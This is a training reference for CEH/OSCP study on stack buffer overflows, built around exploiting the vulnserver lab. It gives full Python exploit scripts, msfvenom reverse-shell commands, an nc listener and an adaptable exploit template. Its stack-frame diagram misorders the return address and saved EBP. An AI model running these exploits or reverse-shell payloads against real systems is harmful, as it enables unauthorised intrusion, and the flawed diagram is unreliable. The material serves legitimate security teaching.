---
tags:
  - buffer-overflow
  - exploit-development
  - stack-overflow
  - memory-corruption
  - assembly
  - registers
  - EIP
  - mona
  - immunity-debugger
  - msfvenom
  - shellcode
  - ASLR
  - DEP
  - ROP
  - CEH-v13
  - OSCP
  - deep-dive
aliases:
  - Buffer Overflow Complete Reference
  - Stack Buffer Overflow Deep Dive
  - BOF Reference
date: 2026-06-19
---

# Buffer Overflow — Complete Deep-Dive Reference

> This is a standalone conceptual and practical reference. It covers everything you need to understand, identify, and exploit stack-based buffer overflows from first principles — not just the CEH lab steps, but the underlying mechanics that let you adapt to any target.

---

## Part 1 — How Memory Works (The Foundation)

Before you can break something, you need to know exactly how it is built.

### Virtual Memory Layout of a Running Process

When a program runs, the OS gives it a virtual address space divided into distinct segments:

```
High Memory Addresses
┌─────────────────────┐
│      STACK          │  ← Grows DOWNWARD (toward lower addresses)
│   (local vars,      │    Function calls live here
│    return addrs,    │
│    stack frames)    │
├─────────────────────┤
│         ↓           │
│    (unmapped gap)   │
│         ↑           │
├─────────────────────┤
│      HEAP           │  ← Grows UPWARD (toward higher addresses)
│  (dynamic memory,   │    malloc(), new() live here
│   malloc'd buffers) │
├─────────────────────┤
│      BSS            │  Uninitialized global/static variables
├─────────────────────┤
│      DATA           │  Initialized global/static variables
├─────────────────────┤
│      TEXT           │  The actual compiled program code (read-only)
└─────────────────────┘
Low Memory Addresses
```

> [!important] Critical Insight
> The stack **grows downward** — toward lower addresses. When you push data onto the stack, the **stack pointer decreases**. This is counterintuitive but fundamental to understanding why overflow of a local variable can overwrite the return address above it.

---

### The Stack in Detail

The stack is a **Last-In-First-Out (LIFO)** data structure. Think of it as a plate stack — the last plate put on is the first taken off.

**What lives on the stack:**
- Local variables of functions
- Function arguments (in 32-bit; registers in 64-bit)
- **Return addresses** (where to go after a function finishes)
- Saved frame pointers (EBP)

**Stack frame layout when a function is called:**

```
Higher Addresses (older stack frames)
┌─────────────────────────┐
│   Caller's stack frame  │
├─────────────────────────┤  ← EBP points here (Base Pointer / Frame Pointer)
│  Saved EBP (old frame)  │  ← 4 bytes (x86) pushed when entering function
├─────────────────────────┤
│   Return Address (EIP)  │  ← 4 bytes — WHERE TO GO when function returns
├─────────────────────────┤
│   Function Arguments    │  (pushed before CALL instruction in x86)
├─────────────────────────┤
│   Local Variables       │  ← Your buffers live here — char buf[64] etc.
│   (including buffers)   │
│                         │
│   [Buffer grows DOWN]   │  ← Data written into buf[] fills downward
│                         │
└─────────────────────────┘  ← ESP points here (Stack Pointer = top of stack)
Lower Addresses (current stack top)
```

**The vulnerability in one sentence:** A local buffer `buf[64]` is near the bottom of the stack frame. If you write 100 bytes into it, the overflow travels upward through the stack frame, past the saved EBP, and overwrites the **Return Address** — which is just EIP waiting to be popped into the instruction pointer when the function returns.

---

### CPU Registers — What Each One Does

Registers are tiny, ultra-fast memory inside the CPU itself. In x86 (32-bit):

| Register | Name | Purpose in Exploit Dev |
|---|---|---|
| **EIP** | Instruction Pointer | Points to the NEXT instruction to execute. **This is what you control.** |
| **ESP** | Stack Pointer | Points to the current TOP of the stack (lowest used address) |
| **EBP** | Base Pointer | Points to the bottom of the current stack frame (used for stable variable access) |
| **EAX** | Accumulator | General purpose — often holds function return values |
| **EBX** | Base | General purpose |
| **ECX** | Counter | General purpose — often used in loop counters |
| **EDX** | Data | General purpose — often used in I/O operations |
| **ESI** | Source Index | Used in string operations |
| **EDI** | Destination Index | Used in string operations |

**x64 equivalents:** RIP, RSP, RBP, RAX, RBX, RCX, RDX, RSI, RDI, R8–R15 (all 64-bit extended)

> [!important] The Only Register That Matters for Basic BOF
> **EIP is the target.** Control EIP = control what code executes next. Everything in a stack buffer overflow is about finding the exact position in your input that lands in EIP, then pointing EIP at your shellcode.

---

### What Happens During a Function Call (Step by Step)

Understanding `CALL` and `RET` instructions is the core of why BOF works:

```
1. Caller pushes function arguments onto the stack (x86)
2. Caller executes: CALL func_address
   → CPU automatically pushes EIP+4 (next instruction = return address) onto stack
   → CPU jumps to func_address (EIP = func_address)
3. Inside the function prologue:
   PUSH EBP         → saves caller's base pointer
   MOV EBP, ESP     → sets new base pointer (current stack top)
   SUB ESP, N       → allocates N bytes for local variables (creates the buffer space)
4. Function body executes... your local variables (buffers!) live in this space
5. Function epilogue:
   MOV ESP, EBP     → restore stack pointer
   POP EBP          → restore caller's base pointer
   RET              → pops the saved return address off the stack INTO EIP
                    → execution jumps back to caller

THE ATTACK: Overflow the local buffer in step 4 to overwrite the return address
pushed in step 2. When RET executes in step 5, it pops YOUR value into EIP.
```

---

## Part 2 — Memory Protections & Why They Exist

Modern systems have multiple defenses against BOF. You need to know them for two reasons: to understand why the CEH lab works (vulnserver has NO protections), and to know what extra steps real-world exploitation requires.

### 1. ASLR — Address Space Layout Randomization

**What it does:** Randomizes the base addresses of the stack, heap, and loaded libraries every time a process starts. You cannot hardcode a return address — it changes each run.

**Why vulnserver lab works without worrying about this:** `essfunc.dll` is compiled without ASLR support. Its addresses are **static** every run. `!mona modules` reveals this — the `ASLR` column shows `False`.

**Real-world bypasses:**
- **Info leak vulnerability** — find a vulnerability that leaks a memory address, calculate offsets from it
- **Brute force** (32-bit only — only 16 bits of entropy on some systems)
- **ret2plt / ret2libc** — return into known sections of libraries rather than hardcoded addresses
- **ROP chains** — chain existing code gadgets together (bypasses both ASLR and DEP)

### 2. DEP / NX — Data Execution Prevention / No-Execute

**What it does:** Marks memory regions as either executable OR writable, never both. The stack (where your shellcode sits) is marked **writable but NOT executable**. Trying to jump to shellcode on the stack triggers an access violation.

**Why it matters:** Even if you control EIP and point it at your shellcode on the stack, DEP/NX will prevent the shellcode from executing.

**Real-world bypass:**
- **ROP (Return-Oriented Programming)** — instead of executing shellcode, chain together small existing code snippets ("gadgets") already present in executable memory. Each gadget ends with a `RET` instruction. You control EIP by controlling the return addresses on the stack — never executing new code, only reusing existing code.

### 3. Stack Canaries

**What it does:** The compiler inserts a random 4-byte "canary" value between the local variables and the saved EBP/return address. Before the function returns, it checks if the canary is intact. If you've overflowed to the return address, you've also overwritten the canary — the check fails and the program crashes.

```
Stack layout WITH canary:
┌─────────────────────────┐
│   Return Address (EIP)  │
├─────────────────────────┤
│   Saved EBP             │
├─────────────────────────┤
│   CANARY VALUE          │  ← If this is modified → crash before RET
├─────────────────────────┤
│   Local Buffers         │  ← Overflow starts here
└─────────────────────────┘
```

**Real-world bypass:** Leak the canary value via a format string vulnerability or another read primitive, then include the correct canary value in your overflow payload.

### 4. Why vulnserver Has No Protections

When you run `!mona modules` in the lab, you see columns: `Rebase`, `SafeSEH`, `ASLR`, `NXCompat`, `OS DLL`. For `essfunc.dll`, ALL are `False`. This is a deliberately vulnerable DLL compiled without any protections — a controlled training environment.

| Protection | Flag in mona | What `False` means |
|---|---|---|
| Rebase | Rebase | Address does NOT change between runs |
| SafeSEH | SafeSEH | Exception handlers are NOT validated |
| ASLR | ASLR | Base address is NOT randomized |
| NXCompat | NXCompat | Stack IS executable (DEP disabled) |

---

## Part 3 — The Complete Exploitation Methodology

Every stack buffer overflow follows this exact sequence. Miss a step and the exploit fails silently.

```
STEP 1: Spiking       → Find WHICH function is vulnerable
STEP 2: Fuzzing       → Find APPROXIMATELY how many bytes cause the crash
STEP 3: Find Offset   → Find EXACTLY which bytes land in EIP
STEP 4: Confirm EIP   → Verify you control EIP precisely
STEP 5: Bad Chars     → Identify bytes that break shellcode
STEP 6: Find Module   → Find a stable JMP ESP address (no ASLR/NX)
STEP 7: Shellcode     → Generate your payload
STEP 8: Fire          → Get the shell
```

---

### Step 1 — Spiking (Find the Vulnerable Function)

**Why:** A server may have 10+ functions/commands. You don't want to manually test each one. Spiking sends malformed, oversized data to each function to see which one crashes the process.

**Tool:** `generic_send_tcp` + spike template (`.spk` file)

A **spike template** defines the protocol structure for one command:

```
s_readline();           // Read the server's banner/greeting line
s_string("TRUN ");      // Send the command name + space (static)
s_string_variable("0"); // The variable part — SPIKE will fuzz this with large inputs
```

```bash
# Send spike to test TRUN function
generic_send_tcp <target_ip> <port> trun.spk 0 0
#                                              ^ ^
#                                      SKIPVAR SKIPSTR (start from 0,0)
```

**How to interpret results:**
- **Immunity Debugger stays "Running"** → function handled the data safely → NOT vulnerable
- **Immunity Debugger changes to "Paused"** + registers show `41414141` → **CRASHED** → VULNERABLE

When `EIP = 41414141` (hex for "AAAA"), SPIKE has overflowed the function's buffer and overwritten EIP with 'A' bytes. This is your target function.

---

### Step 2 — Fuzzing (Approximate Crash Size)

**Why:** You need to know roughly how many bytes cause the crash so you know what length pattern to generate in Step 3.

**Concept:** Send an ever-growing buffer of 'A' bytes in a loop. Increase size each iteration. Record how many bytes crash the server.

```python
# fuzz.py concept (simplified)
import socket, sys

buffer = ["A"]
counter = 100

while len(buffer) <= 30:
    buffer.append("A" * counter)
    counter += 200

for string in buffer:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('10.10.1.11', 9999))
        s.send(('TRUN /.:/' + string).encode('latin-1'))
        s.close()
    except:
        print(f"Crashed at approximately {len(string)} bytes")
        sys.exit()
```

**Lab result:** Crashes at ~10,200 bytes. EIP is NOT yet overwritten cleanly — the data is bigger than the buffer but hasn't been tuned to hit EIP precisely. This gives you a number to work with.

> [!important] Fuzzing vs Spiking
> **Spiking** = find the vulnerable function. **Fuzzing** = determine crash size. They look similar but serve different purposes. After fuzzing you know the approximate buffer length — the next step turns "approximate" into "exact".

---

### Step 3 — Finding the Exact EIP Offset

**Why:** The crash tells you data overflows, but you need to know EXACTLY which byte position lands in EIP. A buffer of 10,200 'A's crashes it, but EIP is only 4 bytes of that — you need to identify which 4.

**Tool:** Metasploit's `pattern_create` + `pattern_offset`

**How it works:** Instead of 10,200 'A's, generate a **cyclic pattern** — a string where every 4-byte sequence is unique. When the crash happens, whatever is in EIP is a unique 4-byte sequence from the pattern. You can look up which position it was at.

```bash
# Generate a cyclic pattern slightly larger than crash size
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 10400

# Output looks like:
# Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2...
# Every 4 bytes is unique in this sequence
```

```python
# findoff.py — sends the cyclic pattern to the server
import socket

# Replace offset="" with the pattern_create output
offset = "Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2..."  # <-- paste here

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('10.10.1.11', 9999))
s.send(('TRUN /.:/' + offset).encode('latin-1'))
s.close()
```

After the crash, read the EIP value from Immunity Debugger (e.g., `386F4337`):

```bash
# Find the exact offset position of those bytes
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 10400 -q 386F4337
# -q: the 4-byte EIP value from Immunity Debugger
# Output: [*] Exact match at offset 2003
```

**Result:** EIP is overwritten starting at byte 2003. That means bytes 2004–2007 (4 bytes) in your payload control EIP.

---

### Step 4 — Confirming EIP Control

**Why:** Before continuing, verify your offset math is correct. Send exactly 2003 'A's followed by exactly 4 'B's — EIP should show `42424242` (hex for "BBBB").

```python
# overwrite.py — confirms EIP control
import socket

# Breakdown:
# [2003 x "A"] = fills buffer up to exactly the EIP position
# [4 x "B"]    = these 4 bytes land exactly in EIP
# ["C" * 200]  = fills space after EIP (will land in ESP area — future shellcode goes here)

payload = b"A" * 2003 + b"B" * 4 + b"C" * 200

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('10.10.1.11', 9999))
s.send(b'TRUN /.:/' + payload)
s.close()
```

**Expected result in Immunity Debugger:**
- `EIP = 42424242` ✓ (your B's)
- `ESP` points into the C's region ✓

This is the "aha" moment — you have demonstrated precise, repeatable control over the instruction pointer.

> [!important] Visualizing the Stack at This Point
> ```
> [2003 x 'A'] [EBP][42424242][CCCCCCCC...]
>               ↑              ↑
>          saved EBP       ESP points here
>                            (your future shellcode goes here)
> ```

---

### Step 5 — Identifying Bad Characters

**Why:** Shellcode is arbitrary binary data. But some bytes are interpreted specially by the application/protocol and will corrupt your payload:

| Byte | Name | Why it's bad |
|---|---|---|
| `\x00` | Null byte | Terminates C strings — truncates everything after it |
| `\x0a` | Line feed (newline) | Many protocols treat this as end-of-input |
| `\x0d` | Carriage return | Same — HTTP/SMTP line endings |
| `\xff` | Sometimes bad | Depends on the application |

**Not all applications have the same bad chars** — `\x00` is almost always bad, others depend on the protocol and code. You must test ALL bytes.

```python
# badchars.py — sends every byte value \x01 through \xff after the EIP overwrite
import socket

# Generate full test array (all bytes except \x00)
badchars = (
    b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f"
    b"\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f"
    # ... all the way to \xff
)

payload = b"A" * 2003 + b"B" * 4 + badchars

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('10.10.1.11', 9999))
s.send(b'TRUN /.:/' + payload)
s.close()
```

**How to check in Immunity Debugger:**
1. After crash: right-click `ESP` register → **Follow in Dump**
2. The bottom-left hex dump panel shows raw bytes at ESP
3. Scroll through — you should see a sequential series: `01 02 03 04 05 06...`
4. If the sequence skips a byte or the bytes after a certain point are garbled → that byte is a bad char
5. Note all bad chars → exclude them from shellcode generation with `-b` in msfvenom

---

### Step 6 — Finding a JMP ESP (The Trampoline)

#### Why You Can't Just Point EIP at the Stack

Even though you can put shellcode after your EIP overwrite (where ESP points), you cannot hardcode the stack address — the exact address changes slightly between runs due to environment differences (env variables, command line args, etc.).

**The solution: JMP ESP**

`JMP ESP` is a single 2-byte assembly instruction (`\xff\xe4`) that says "jump to whatever address ESP currently holds." Instead of hardcoding a stack address in EIP, you:

1. Find a `JMP ESP` instruction in a **stable, non-ASLR** module
2. Put THAT module's `JMP ESP` address in EIP
3. When the overflow triggers → EIP = JMP ESP address → CPU executes `JMP ESP` → CPU jumps to ESP → ESP points to your shellcode → shellcode executes

```
Execution flow:
[overflow happens]
EIP ← 0x625011af     (address of JMP ESP in essfunc.dll)
CPU executes at 0x625011af → instruction is JMP ESP
ESP currently points to: [start of your shellcode]
CPU jumps to ESP → shellcode executes
```

This is called a **trampoline technique** — you use an existing instruction to bounce execution into your shellcode.

#### Finding the JMP ESP Address

```
# In Immunity Debugger — find modules with NO memory protection
!mona modules

# Look for a module where: Rebase=False, SafeSEH=False, ASLR=False, NXCompat=False
# In the lab: essfunc.dll matches all criteria
```

```bash
# Convert JMP ESP to its hex opcode
python3 converter.py
# Input: JMP ESP
# Output: ff e4  (or \xff\xe4)
```

```
# Search for that opcode inside the safe module
!mona find -s "\xff\xe4" -m essfunc.dll
# Output: found at address 0x625011af
```

**Little-endian encoding:** x86 stores multi-byte values with the least significant byte first. The address `0x625011af` becomes `\xaf\x11\x50\x62` in your payload.

```python
# In your exploit:
EIP = b"\xaf\x11\x50\x62"   # 0x625011af in little-endian

payload = b"A" * 2003 + EIP + shellcode
#          ^^^^^^^^^ buffer fill  ^^^ JMP ESP  ^^^ your code
```

> [!important] Verifying with a Breakpoint
> Before finalizing, set a breakpoint at `0x625011af` in Immunity Debugger (navigate there with `Go to address`, press F2). Run your payload — Immunity pauses exactly at your JMP ESP. This confirms execution will reach your instruction before continuing to shellcode.

---

### Step 7 — Generating Shellcode with msfvenom

```bash
msfvenom -p windows/shell_reverse_tcp \
         LHOST=10.10.1.13 \
         LPORT=4444 \
         EXITFUNC=thread \
         -f c \
         -a x86 \
         -b "\x00"
```

**Flag-by-flag explanation:**

| Flag | Value | Meaning |
|---|---|---|
| `-p` | `windows/shell_reverse_tcp` | Payload type — stageless reverse TCP shell for Windows |
| `LHOST` | Your IP | Where the shell calls back to |
| `LPORT` | 4444 | Port to connect back on |
| `EXITFUNC=thread` | thread | On exit, terminate only the thread (not whole process) — avoids crashing the target |
| `-f c` | c | Output format — C-style byte array (usable in Python as bytes) |
| `-a x86` | x86 | Target architecture — 32-bit (vulnserver is 32-bit) |
| `-b` | `"\x00"` | Bytes to AVOID in shellcode — msfvenom will encode around them |

**EXITFUNC options:**

| Option | Behavior |
|---|---|
| `thread` | Terminates only current thread — target process keeps running |
| `process` | Kills entire process — may crash server |
| `seh` | Uses Structured Exception Handling exit — for SEH-based exploits |

> [!warning] Stageless vs Staged
> `windows/shell_reverse_tcp` = **stageless** — full shellcode in one payload.
> `windows/meterpreter/reverse_tcp` = **staged** — sends a small stager first, then downloads the full Meterpreter from the attacker. For BOF exploits, **stageless is safer** — less complexity, no second stage dependency.

---

### Step 8 — Final Exploit Script & NOP Sled

```python
# shellcode.py — complete exploit
import socket

# ---- CONFIGURATION ----
RHOST = "10.10.1.11"
RPORT = 9999
OFFSET = 2003
EIP = b"\xaf\x11\x50\x62"   # 0x625011af JMP ESP in essfunc.dll (little-endian)

# ---- NOP SLED ----
# \x90 = NOP (No Operation) — CPU skips over it harmlessly
# Pad with NOPs before shellcode to absorb minor ESP misalignment
nops = b"\x90" * 16

# ---- SHELLCODE ----
# Generated by msfvenom — paste here
shellcode = (
    b"\xdb\xc0\xd9\x74\x24\xf4\x5a..."  # <-- msfvenom output goes here
)

# ---- BUILD PAYLOAD ----
payload = b"A" * OFFSET + EIP + nops + shellcode

# ---- FIRE ----
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((RHOST, RPORT))
s.send(b"TRUN /.:/" + payload)
s.close()
```

```
Stack layout at execution:
[AAAA...2003 bytes...AAAA] [EIP=JMP ESP] [NOPS x16] [SHELLCODE]
                            ↑ CPU jumps   ↑ landing   ↑ actual
                            here first    zone         execution
```

**Why the NOP sled?** After JMP ESP lands on ESP, small differences in stack layout (environment variables, timing) might push ESP a few bytes off. A NOP sled of 8–32 bytes ensures execution slides safely into shellcode even with minor misalignment.

```bash
# On attacker machine — start listener BEFORE firing exploit
nc -nvlp 4444

# Fire the exploit
python3 shellcode.py

# Shell appears in the nc window
whoami
```

---

## Part 4 — The Complete Exploit Script Structure

This is the canonical structure you can adapt for any basic stack BOF:

```python
import socket, sys

# ==============================================================
# TARGET
# ==============================================================
RHOST = "TARGET_IP"
RPORT = TARGET_PORT

# ==============================================================
# OFFSET — bytes to fill before EIP (from pattern_offset)
# ==============================================================
OFFSET = 2003

# ==============================================================
# EIP — address of JMP ESP in a module with no protections
# NOTE: little-endian byte order
# ==============================================================
EIP = b"\xaf\x11\x50\x62"   # 0x625011af

# ==============================================================
# BAD CHARS — excluded from shellcode with msfvenom -b
# ==============================================================
# BADCHARS = "\x00\x0a\x0d"  (example)

# ==============================================================
# NOP SLED — absorbs minor ESP misalignment
# ==============================================================
NOPS = b"\x90" * 16

# ==============================================================
# SHELLCODE
# msfvenom -p windows/shell_reverse_tcp LHOST=x.x.x.x LPORT=4444
#           EXITFUNC=thread -f c -a x86 -b "\x00"
# ==============================================================
SHELLCODE = (
    b""  # paste msfvenom output here
)

# ==============================================================
# BUILD AND SEND
# ==============================================================
payload = b"A" * OFFSET + EIP + NOPS + SHELLCODE

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((RHOST, RPORT))
    banner = s.recv(1024)
    print(f"[*] Connected: {banner.decode()}")
    s.send(b"TRUN /.:/" + payload)
    print("[*] Payload sent")
    s.close()
except Exception as e:
    print(f"[-] Error: {e}")
    sys.exit()
```

---

## Part 5 — Immunity Debugger Layout Guide

Immunity Debugger has 4 main panels:

```
┌────────────────────────────────┬─────────────────────────────┐
│  TOP-LEFT: DISASSEMBLY         │  TOP-RIGHT: REGISTERS       │
│  Shows assembly instructions   │  EIP, ESP, EBP, EAX etc.   │
│  EIP arrow shows current pos   │  Watch these during crash   │
├────────────────────────────────┼─────────────────────────────┤
│  BOTTOM-LEFT: HEX DUMP         │  BOTTOM-RIGHT: STACK VIEW   │
│  Raw memory contents           │  Stack contents at ESP      │
│  Follow in Dump from ESP here  │  Shows return addresses     │
│  Bad char analysis done here   │                             │
└────────────────────────────────┴─────────────────────────────┘
│  STATUS BAR (bottom)                                          │
│  Shows: Running / Paused / Access Violation                   │
└───────────────────────────────────────────────────────────────┘
```

**Key Immunity Debugger operations:**

| Action | How |
|---|---|
| Attach to process | File → Attach → select process |
| Run attached process | F9 or Run button |
| Set breakpoint | Navigate to address, press F2 |
| Follow ESP in dump | Right-click ESP register → Follow in Dump |
| Go to address | Ctrl+G → type address |
| mona commands | Type in bottom input bar: `!mona modules` |

---

## Part 6 — mona.py Command Reference

`mona.py` is a Python plugin for Immunity Debugger for exploit development automation.

**Install:** Copy `mona.py` to `C:\Program Files (x86)\Immunity Inc\Immunity Debugger\PyCommands\`

| Command | Purpose |
|---|---|
| `!mona modules` | List all loaded modules with their protection flags |
| `!mona find -s "\xff\xe4" -m module.dll` | Find all JMP ESP instructions in a specific module |
| `!mona findmsp` | Find cyclic pattern offset (alternative to pattern_offset.rb) |
| `!mona jmp -r esp` | Find all JMP ESP/CALL ESP gadgets across all modules |
| `!mona bytearray -b "\x00"` | Generate byte array for bad char comparison |
| `!mona compare -f path\bytearray.bin -a ESP_address` | Automatically identify bad chars by comparing expected vs actual bytes |
| `!mona rop -m module.dll` | Find ROP gadgets in a module |
| `!mona suggest` | Suggest an exploit structure based on current crash state |

---

## Part 7 — Adapting This to Real Targets

### What Changes in Different BOF Scenarios

| Scenario | What's Different | Approach |
|---|---|---|
| **Different protocol** | Command format and delimiters | Adjust spike template (`s_string("CMD ")`) |
| **64-bit target** | RIP instead of EIP, different calling convention | Use 8-byte addresses, registers are RIP/RSP/RBP |
| **ASLR enabled** | Addresses randomize | Need an information leak first to defeat ASLR |
| **DEP/NX enabled** | Stack not executable | Use ROP chain instead of direct shellcode |
| **Canary enabled** | Need canary value | Leak canary via separate vulnerability first |
| **Different OS** | Linux vs Windows | Different shellcode, different ABI, different tools (pwndbg/GDB instead of Immunity) |
| **Network protocol varies** | TCP vs UDP, binary vs text | Adjust socket type and payload encoding |

### Linux BOF — Key Differences

On Linux, the same concepts apply but different tools are used:

```bash
# Install pwndbg (enhanced GDB)
git clone https://github.com/pwndbg/pwndbg
cd pwndbg && ./setup.sh

# Run target under GDB
gdb ./vulnerable_binary

# In pwndbg
run $(python3 -c "print('A'*200)")   # overflow attempt
info registers                        # check EIP/RIP
pattern create 200                    # cyclic pattern
pattern offset <value>                # find offset
```

**Python library for Linux exploit dev:**

```python
from pwn import *

# pwntools makes Linux exploit development much cleaner
p = process('./vulnerable_binary')
# or for remote:
p = remote('target_ip', 1337)

# Send payload
payload = b"A" * offset + p32(jmp_esp_addr) + shellcode
p.send(payload)
p.interactive()
```

---

## Part 8 — Beyond Stack Overflow (What Comes Next)

### Heap Overflow
Instead of overflowing a stack buffer, overflow a heap-allocated buffer. More complex because heap metadata (malloc headers/footers) separates chunks — overflowing can corrupt metadata, leading to arbitrary writes or use-after-free conditions.

### SEH (Structured Exception Handler) Overflow
Windows uses a chain of exception handlers. Each is stored on the stack as `[next_SEH_record][handler_address]`. Overflowing past the return address INTO the SEH chain lets you overwrite a handler. When the overflow causes an exception, your malicious handler gets called.

```
Stack layout with SEH:
[buffer][saved_EBP][return_addr][next_SEH][SE_handler] ← overwrite here
```

### Format String Vulnerabilities
When user input is passed directly as a format string to `printf()` — e.g., `printf(user_input)` instead of `printf("%s", user_input)`. Allows arbitrary memory reads (`%x`, `%s`) and writes (`%n`). Different class entirely but same end goal — controlled code execution.

### Return-Oriented Programming (ROP)
When DEP/NX is enabled, shellcode on the stack can't execute. Instead, chain existing executable code snippets ("gadgets") each ending in `RET`. Your overflow payload is a chain of return addresses — each RET pops the next address, executing a gadget, returning, running another gadget, etc. You can build system calls entirely from existing code.

```
ROP chain on stack:
[pop rdi; ret] ["/bin/sh\0" addr] [pop rsi; ret] [0] [system() addr]
```

---

## Quick Reference — All Values at a Glance

### Hex Character Meanings (Common in Debuggers)

| Hex | ASCII | Notes |
|---|---|---|
| `41` | `A` | Buffer fill — EIP shows `41414141` = all A's |
| `42` | `B` | EIP test — `42424242` = EIP confirmed controlled |
| `43` | `C` | After EIP — `43434343` = ESP area / future shellcode zone |
| `90` | NOP | No Operation — slides execution forward |
| `ff e4` | JMP ESP | The trampoline instruction |
| `00` | NULL | Always a bad char — terminates C strings |

### Pattern Create / Offset Reference

```bash
# Create 5000-byte pattern
pattern_create.rb -l 5000

# Find offset of value "Bk5B" in a 5000-byte pattern  
pattern_offset.rb -l 5000 -q 426b3542

# msfvenom — generate staged reverse shell, exclude null + newline
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 EXITFUNC=thread -f python -a x86 -b "\x00\x0a\x0d"
# -f python  → outputs as Python bytes (b"\x...")
# -f c       → outputs as C array (\x...)
# -f raw     → raw binary
```

### msfvenom Format Flags

| `-f` value | Output format | Use case |
|---|---|---|
| `c` | C-style array | Paste into C code |
| `python` | Python bytes | Paste into Python exploit |
| `raw` | Raw binary | Pipe to netcat or write to file |
| `exe` | Windows executable | Standalone payload binary |
| `elf` | Linux ELF binary | Standalone Linux payload |
| `asp` | ASP web shell | Web exploitation |

---

## Exam Cheatsheet — Buffer Overflow

### 7-Step Order (Must Know for CEH)

| Step | Tool | What You Find |
|---|---|---|
| 1 — Spiking | `generic_send_tcp` + `.spk` file | Which function crashes (EIP = 41414141) |
| 2 — Fuzzing | `fuzz.py` | Approximate crash byte count |
| 3 — Pattern Create | `pattern_create.rb -l <size>` | Unique cyclic pattern to send |
| 4 — Pattern Offset | `pattern_offset.rb -l <size> -q <EIP_hex>` | Exact byte offset of EIP |
| 5 — EIP Confirm | `overwrite.py` (A*offset + BBBB) | EIP = 42424242 → confirmed control |
| 6 — Bad Chars | `badchars.py` → Follow ESP in Dump | Which bytes corrupt shellcode |
| 7 — Find JMP ESP | `!mona modules` + `!mona find -s "\xff\xe4" -m dll` | Stable return address |
| 8 — Shellcode | `msfvenom` + `nc -nvlp 4444` | Shell |

### Key Distinctions

- **EIP** = controls WHERE code executes — this is your target
- **ESP** = points to the top of the stack — where your shellcode lands after JMP ESP
- **JMP ESP** = `\xff\xe4` — the trampoline that redirects EIP → shellcode
- **Little-endian** = address bytes reversed in payload (`0x625011af` → `\xaf\x11\x50\x62`)
- **NOP sled** = `\x90` bytes before shellcode — absorbs small ESP misalignment
- **EXITFUNC=thread** = clean exit — doesn't crash the target process on shell close
- **Stageless** (`shell_reverse_tcp`) vs **Staged** (`meterpreter/reverse_tcp`) — stageless is preferred for BOF (no second-stage dependency)
- **Bad chars** = bytes that corrupt shellcode, found by testing `\x01`–`\xff` in ESP region
